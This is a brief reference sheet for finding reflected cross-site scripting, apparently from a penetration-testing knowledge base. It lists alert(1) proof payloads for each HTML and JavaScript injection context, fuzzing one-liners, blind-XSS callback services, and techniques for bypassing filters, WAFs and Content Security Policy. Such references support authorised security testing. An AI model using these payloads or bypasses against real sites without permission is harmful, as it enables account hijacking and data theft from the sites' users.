# reflected-xss — Reference: contexts, payloads, CSP, tools

Load on demand. OWASP A05:2025 Injection (XSS folded in), CWE-79, WSTG INPV-01/02.

## Context → escape table

| Context | Example | Escape/payload direction |
|---|---|---|
| HTML body | `<div>REFLECT</div>` | `"><svg onload=alert(1)>` |
| Attribute (double-quoted) | `alt="REFLECT"` | `" onmouseover=alert(1) x="` |
| Attribute (unquoted) | `alt=REFLECT` | ` onmouseover=alert(1)` |
| JS string | `var x = "REFLECT";` | `";alert(1);//` |
| URL context | `href="REFLECT"` | `javascript:alert(1)` |
| HTML comment | `<!-- REFLECT -->` | `--><script>alert(1)</script>` |

## Tools

| Tool | Role | Usage |
|---|---|---|
| ffuf + qsreplace | reflect markers/payloads across params | `cat fuzz-targets.txt \| qsreplace 'xss'"><zz' \| httpx -mr 'xss'"><zz'` |
| gf | filter URL lists for XSS-prone params | `cat urls.txt \| gf xss` |
| XSS polyglots | one payload, many contexts | PayloadsAllTheThings `polyglot.txt` |
| Burp Collaborator / XSS Hunter / interactsh | blind XSS callbacks | fire from admin-only or email-rendered reflections |
| CSP Evaluator (Google) | audit CSP for bypasses | paste policy; look for whitelisted domains with JSONP, unsafe-inline, wildcard |
| headless chromium | execution proof + screenshot | `chromium --headless --screenshot=poc.png 'https://app.t.com/?q=<payload>'` |

## Filter bypass categories

- Blacklist → case variation, tags/attrs split (`<svg/onload=`), encoding (`&lt;` double-encoded)
- WAF → double URL-encode, HTTP parameter pollution, path-based reflection
- CSP → whitelisted-domain gadgets (JSONP `callback`), `unsafe-inline` in script-src, base-uri hijack, dangling markup

## Best-in-field reading

See `../../RESOURCES.md` (xss section).
